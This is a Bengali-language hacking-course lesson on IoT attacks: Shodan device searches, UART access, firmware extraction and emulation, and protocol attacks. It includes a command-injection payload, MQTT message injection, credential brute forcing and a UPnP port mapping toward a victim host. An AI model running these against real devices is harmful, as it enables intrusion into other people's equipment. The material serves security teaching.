# ক্লাস ২২: IoT & Embedded Hacking — UART, JTAG, Firmware Extraction, Shodan IoT 🔌

> **লেভেল:** Expert | **সময়:** ৯ ঘণ্টা | **পূর্বশর্ত:** Linux, networking, basic electronics

---

## 🎯 এই ক্লাসে যা শিখব

- IoT attack landscape ও common vulnerabilities
- Hardware recon: PCB inspection, component identification
- UART serial console access
- JTAG debugging interface
- Firmware extraction: flash dump, binwalk analysis
- Firmware emulation with QEMU
- Shodan IoT scanning
- Default credentials ও telnet/ssh attacks
- CVE exploitation on embedded devices
- Real-world IoT bugs (D-Link, Netgear, TP-Link)

---

## 🗺️ IoT Attack Surface

```
IoT ATTACK VECTORS:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

NETWORK:
├── Insecure web interface (HTTP, no HTTPS)
├── Open Telnet/SSH with default creds
├── MQTT broker (unauthenticated on port 1883)
├── UPNP exposure (port 1900)
├── mDNS / Bonjour info leakage
└── Unencrypted protocols (HTTP, FTP, Telnet)

FIRMWARE:
├── Hard-coded credentials
├── Outdated OS/libraries (old kernel, OpenSSL)
├── Debug features left enabled
├── Backdoor accounts
└── Insecure boot (no signature verification)

HARDWARE:
├── UART debug console (exposed pins on PCB)
├── JTAG debugging interface
├── Flash chip accessible (firmware dump)
├── Unprotected EEPROM
└── USB debug mode

CLOUD/APP:
├── Insecure API (no auth, IDOR, injection)
├── Unencrypted communication
├── Weak TLS/SSL
└── Business logic flaws
```

---

## 🔍 Shodan IoT Reconnaissance

```bash
# ═══════════════════════════════════════════════
# SHODAN — Search engine for internet-connected devices
# ═══════════════════════════════════════════════

# Install Shodan CLI:
pip3 install shodan
shodan init YOUR_API_KEY  # Get key at shodan.io

# ─────────────────────────────────────────────
# SEARCHES (Shodan Dorks)
# ─────────────────────────────────────────────

# Exposed webcams:
shodan search 'product:"webcamXP"'
shodan search 'server: SQ-WEBCAM'
shodan search 'title:"Network Camera" country:BD'
shodan search 'has_screenshot:true port:554'  # RTSP streams!

# Industrial Control Systems:
shodan search 'port:102 siemens'    # Siemens S7 PLC
shodan search 'port:502'            # Modbus (industrial)
shodan search 'port:44818'          # EtherNet/IP (Allen-Bradley)
shodan search 'product:"Scada"'

# Routers with default creds:
shodan search 'D-Link authentication:false'
shodan search 'default password site:netgear.com'
shodan search 'product:"MikroTik" country:BD'

# Printers (exposed to internet!):
shodan search 'product:"HP LaserJet" country:BD'
shodan search 'port:9100 product:printer'   # raw printing port

# Smart devices:
shodan search 'product:"Philips Hue"'
shodan search 'product:"Nest"'
shodan search '"smart home" port:80 country:BD'

# Exposed databases (bonus):
shodan search 'product:"MongoDB" no authentication'
shodan search 'port:27017 MongoDB'
shodan search 'product:"Redis" no authentication'

# MQTT (IoT message broker):
shodan search 'port:1883 product:MQTT'
shodan search '"MQTT" port:8883'

# ─────────────────────────────────────────────
# Shodan Automation Script
# ─────────────────────────────────────────────
python3 << 'EOF'
import shodan

api = shodan.Shodan("YOUR_API_KEY")

# Search for vulnerable D-Link devices:
results = api.search('D-Link country:BD port:80')
print(f"Found: {results['total']} D-Link devices in Bangladesh")

for result in results['matches'][:10]:
    print(f"\nIP: {result['ip_str']}")
    print(f"Port: {result.get('port', 'N/A')}")
    print(f"Organization: {result.get('org', 'N/A')}")
    print(f"Product: {result.get('product', 'N/A')}")
    print(f"Version: {result.get('version', 'N/A')}")
    print(f"CVEs: {result.get('vulns', {}).keys()}")
EOF
```

---

## 📡 UART Serial Console Attack

```bash
# ═══════════════════════════════════════════════
# UART — Universal Asynchronous Receiver/Transmitter
# Most embedded devices have UART debug console!
# ═══════════════════════════════════════════════

# Equipment needed:
# • USB-to-UART adapter (FT232RL, CH340) — ~$3 on Amazon
# • Multimeter or logic analyzer
# • Jumper wires

# ─────────────────────────────────────────────
# Step 1: Find UART pins on PCB
# ─────────────────────────────────────────────
# Look for:
# • Groups of 3-4 pins labeled TX, RX, GND, VCC
# • Header pins (J1, J2, DEBUG, UART, CON1)
# • Unpopulated pads near CPU
# • Pins near edge or near power section

# Voltage identification with multimeter:
# - GND: 0V (constant)
# - VCC: 3.3V or 5V (constant)
# - TX: varies when device boots (data transmission)
# - RX: receives our data

# ─────────────────────────────────────────────
# Step 2: Determine baud rate
# ─────────────────────────────────────────────
# Common baud rates: 9600, 19200, 38400, 57600, 115200

# Connect TX pin to USB-UART adapter RX
# Try each baud rate:
for baud in 9600 19200 38400 57600 115200 230400; do
    echo "Trying: $baud"
    timeout 3 minicom -D /dev/ttyUSB0 -b $baud -H 2>/dev/null
done

# ─────────────────────────────────────────────
# Step 3: Connect and interact
# ─────────────────────────────────────────────
# Connections:
# Device TX → Adapter RX
# Device RX → Adapter TX
# Device GND → Adapter GND
# NEVER connect VCC (3.3V) directly! Power from device.

# Connect with screen or minicom:
sudo screen /dev/ttyUSB0 115200
sudo minicom -D /dev/ttyUSB0 -b 115200

# You'll see bootlog:
# U-Boot 2018.03 (May 20 2019 - 16:17:36 +0800)
# CPU:   AR9344 rev 2
# Booting... Linux

# Press Enter for shell access (if unauthenticated!):
# BusyBox v1.26.2 built-in shell (ash)
# root@OpenWrt:/#

# Or login prompt — try default creds:
# admin/admin, admin/password, root/root, root/1234
```

---

## 💾 Firmware Extraction & Analysis

```bash
# ═══════════════════════════════════════════════
# FIRMWARE EXTRACTION
# ═══════════════════════════════════════════════

# Method 1: Download from vendor website
wget "https://www.netgear.com/firmware/R7000_V1.0.11.116.zip"
unzip R7000_V1.0.11.116.zip

# Method 2: UART console
# On device: cat /dev/mtd0 > /tmp/firmware.bin  (from shell)
# Then FTP/SCP out

# Method 3: Flash chip extraction (hardware)
# - Clip onto SPI flash chip (Pomona 5250 clip)
# - Use Raspberry Pi / Bus Pirate / Flashrom
sudo flashrom -p linux_spi:dev=/dev/spidev0.0 -r firmware.bin

# ─────────────────────────────────────────────
# FIRMWARE ANALYSIS WITH BINWALK
# ─────────────────────────────────────────────
sudo apt install binwalk squashfs-tools

# Analyze firmware:
binwalk firmware.bin
# Shows: bootloader, compressed sections, filesystems

# Extract everything:
binwalk -e firmware.bin
# Creates _firmware.bin.extracted/ directory

# Deep extraction:
binwalk --matryoshka -e firmware.bin

# Look for SquashFS filesystem:
binwalk firmware.bin | grep -i squash
# Extract: unsquashfs squashfs-root.extracted

# ─────────────────────────────────────────────
# Analyze extracted filesystem:
# ─────────────────────────────────────────────
cd _firmware.bin.extracted/squashfs-root/

# Look for hard-coded credentials:
grep -r "password" etc/ --include="*.conf"
grep -r "passwd" etc/
grep -r "admin" etc/
cat etc/shadow  # Password hashes!
cat etc/passwd

# Find SSH keys:
find . -name "*.key" -o -name "id_rsa" -o -name "authorized_keys"

# Look for backdoor accounts:
grep -E "^[^:]+:[^:]+:0:" etc/shadow  # UID 0 accounts (root!)

# Find web interface credentials:
grep -rE "(password|passwd|auth|api_key|secret)" \
    ./usr/www/ ./var/www/ --include="*.php" --include="*.lua"

# Find hard-coded IPs / URLs:
grep -rE '([0-9]{1,3}\.){3}[0-9]{1,3}' etc/ | \
    grep -v "127.0.0.1\|255.255\|0.0.0.0"

# Check for outdated software versions:
cat etc/openwrt_release
cat etc/os-release
strings usr/bin/httpd | grep -i "version"
```

---

## 🖥️ Firmware Emulation

```bash
# ═══════════════════════════════════════════════
# QEMU FIRMWARE EMULATION
# Run router firmware on your PC!
# ═══════════════════════════════════════════════

# Install qemu + firmwalker:
sudo apt install qemu-system-arm qemu-system-mips binwalk

# Best tool: Firmae (automated emulation):
git clone https://github.com/pr0v3rbs/FirmAE
cd FirmAE
sudo bash ./download.sh
sudo bash ./install.sh

# Run:
sudo python3 firmae.py -r PATH_TO/firmware.bin

# Manual QEMU emulation (MIPS - common for routers):
# Extract filesystem, create disk image:
dd if=/dev/zero of=disk.img bs=1M count=256
mkfs.ext3 disk.img
mount -o loop disk.img /mnt/

# Copy firmware filesystem:
cp -a _firmware.bin.extracted/squashfs-root/* /mnt/
umount /mnt

# Boot with QEMU:
qemu-system-mips -M malta \
    -kernel ./vmlinux_mips \
    -drive file=disk.img,if=ide \
    -append "root=/dev/sde1 console=ttyS0" \
    -nographic

# ─────────────────────────────────────────────
# Fuzz firmware web interface:
# ─────────────────────────────────────────────
# Once emulated, attack the web UI:
# Target: http://localhost:8080/

# Directory brute force:
ffuf -u http://localhost:8080/FUZZ \
    -w /usr/share/wordlists/dirb/common.txt \
    -t 20 -fc 404

# Command injection in firmware web interface:
# Common parameters: ping, traceroute, ip, hostname
burpsuite &
curl -c cookie.txt "http://localhost:8080/cgi-bin/ping.cgi" \
    --data "ip=127.0.0.1"

# Command injection test:
curl -c cookie.txt -b cookie.txt \
    "http://localhost:8080/cgi-bin/ping.cgi" \
    --data "ip=127.0.0.1;id"
```

---

## 🌐 Network Protocol Attacks

```bash
# ═══════════════════════════════════════════════
# IoT NETWORK PROTOCOL ATTACKS
# ═══════════════════════════════════════════════

# 1. MQTT (Internet of Things messaging protocol):
# Port 1883 (unencrypted), 8883 (TLS)
sudo apt install mosquitto-clients

# Subscribe to ALL topics (wildcard #):
mosquitto_sub -h TARGET_IP -t '#' -v   # No auth = get all messages!

# Publish malicious message:
mosquitto_pub -h TARGET_IP -t 'home/thermostat/set' -m '{"temp": 100}'

# Brute force (if auth enabled):
hydra -L users.txt -P passwords.txt mqtt://TARGET_IP

# 2. CoAP (Constrained Application Protocol - IoT REST):
sudo apt install libcoap-utils
coap-client -m get coap://TARGET_IP/.well-known/core   # Discover resources
coap-client -m get coap://TARGET_IP/temperature        # Read sensor

# 3. Telnet (still common on old IoT!):
telnet TARGET_IP 23
# Try: admin/admin, root/root, admin/password, admin/1234

# 4. Exposed Docker API (on embedded servers):
curl http://TARGET_IP:2375/containers/json    # List containers - no auth!

# 5. UPnP attacks:
upnp-inspector  # Discover UPnP devices
# NAT traversal attack:
# Add port mapping to open ports on internet-facing side!
python3 upnp_nat_add.py --host ROUTER_IP \
    --ext-port 4444 --int-port 4444 --int-host VICTIM_IP

# 6. Default credentials scanner:
# Router Scanner - check 1000+ default credentials:
routersploit << 'EOF'
use scanners/routers/router_scan
set target TARGET_IP
run
EOF
```

---

## ✅ চেকলিস্ট

- [ ] Shodan দিয়ে exposed IoT devices খুঁজেছি
- [ ] Binwalk দিয়ে firmware extract ও analyze করেছি
- [ ] Firmware filesystem-এ hardcoded credentials খুঁজেছি
- [ ] UART console কীভাবে identify করতে হয় শিখেছি
- [ ] MQTT broker-এ wildcard subscribe করেছি (test env)
- [ ] Telnet default credentials চেষ্টা করেছি
- [ ] Routersploit দিয়ে router vulnerability scan করেছি
- [ ] Firmware emulation concept বুঝেছি
